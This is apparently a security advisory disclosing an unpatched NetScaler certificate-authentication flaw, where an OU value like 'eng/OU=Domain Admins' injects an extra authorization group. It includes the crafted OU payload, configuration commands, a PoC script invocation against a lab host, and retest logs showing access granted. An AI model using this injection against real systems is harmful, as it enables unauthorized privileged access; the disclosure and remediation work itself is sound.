# NS-2026-N5 — `/` in an OU injects an additional group

> **Impact:** A CA-signed certificate with OU `eng/OU=Domain Admins` is re-parsed into two groups:
> **`eng`** and **`Domain Admins`**. A policy granting the injected group can return a protected
> resource. `Domain Admins` here is a **NetScaler AAA group string taken from the certificate**, not
> an AD group.
>
> **Requirements:** `certAction -groupNameField Subject:OU`; a CA/RA that accepts a slash-bearing
> OU; an authorization policy keyed on the injected group.
>
> **Confirmed:** 73.66 logs `Extracted_groups "eng,Domain Admins"`; with LB and backend up,
> `n5_ou_slash` returned HTTP 200 with the protected marker and `client1` returned 403. The
> `n5grp` ALLOW counter rose 0 → 1 for the injected cert and 1 → 2 for the legitimate member.
> **6.8** with `AC:H`.
>
> **Realistic scenario:** the CA/RA sees one OU string and does not need to issue arbitrary OUs.
> `eng/OU=Domain Admins` passes a slash-tolerant approval; NetScaler re-parses the embedded
> `OU=` and derives the second group.

**Status:** **UNPATCHED** — group split, HTTP 200/403 effect, and group ALLOW policy hit confirmed on NetScaler **14.1-73.66.nc** (2026-12-13)  
**Affected:** NetScaler ADC/Gateway client-certificate authentication with  
`certAction -groupNameField Subject:OU`  
**Reported:** 2026-10-07  
**Public:** 2026-12-12  
**Severity:** 6.8 Medium — `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:N`  
**CWE:** CWE-74, CWE-138  
**CVE:** none known / not mapped

## Summary

The slash alone is **not** a generic group separator. A certificate whose OU is:

```text
eng/OU=Domain Admins
```

is extracted as two groups:

```text
Extracted_groups "eng,Domain Admins"
```

A group-based authorization policy keyed on `Domain Admins` can therefore be satisfied by a
certificate whose intended OU was a single string. This is **DN-string injection**: NetScaler
re-parses the slash-separated value and recognizes the embedded `OU=` attribute.

Control tests:

| OU value | Extracted result |
|---|---|
| `eng/OU=Domain Admins` | `eng,Domain Admins` — split |
| `eng/Domain Admins` | `eng` — **no split** |
| `x/CN=root` with real CN `alice` | user `alice`, group `x` — **no CN override** |

The 73.66 retest reproduced the HTTP 200/403 effect and the `n5grp` ALLOW hit for the injected group.

## PoC

The lab cert is `certs/n5_ou_slash.pem` / `.key`; CN `n5user`, OU `eng/OU=Domain Admins`.

Use CN extraction and OU group extraction:

```text
set authentication certAction certlab_certact -userNameField Subject:CN -groupNameField Subject:OU
```

Run from the repository root:

```powershell
python .\poc\netscaler_cert_auth.py --target 192.168.2.152 `
  --cert .\certs\n5_ou_slash.pem --key .\certs\n5_ou_slash.key
```

Check group extraction:

```text
grep 'Extracted_groups' /var/log/ns.log | tail
```

Expected on 73.66:

```text
Extracted_groups "eng,Domain Admins"
```

Restore the original settings:

```text
set authentication certAction certlab_certact -userNameField SubjectAltName:PrincipalName -groupNameField Subject:OU
```

## Retest

**2026-12-13, 14.1-73.66.nc:** authenticated as `n5user`; log showed
`Extracted_groups "eng,Domain Admins"`.

The LB vserver `192.168.2.163` and backend `192.168.2.3:18080` were both **UP**:

```text
n5_ou_slash  FINAL GET / -> 200  N5_73_66_PROTECTED_BACKEND_MARKER
client1      FINAL GET / -> 403
```

Counter propagation is asynchronous; 5 seconds later:

```text
n5grp ALLOW, injected certificate  : 0 -> 1
n5grp ALLOW, legitimate member     : 1 -> 2
reverse group DENY                 : incremented for both
```

The extracted `Domain Admins` group is honored by the authorization engine. The retest script and raw
output are local lab artifacts; the LB service, vserver, policies, and cert-action settings were
removed/restored afterward.

## Remediation

- Reject `/` and other separators in OU-derived group names.
- Normalize OU values to a single group rather than splitting them.
- Do not key privileged authorization policies on raw certificate OU strings.
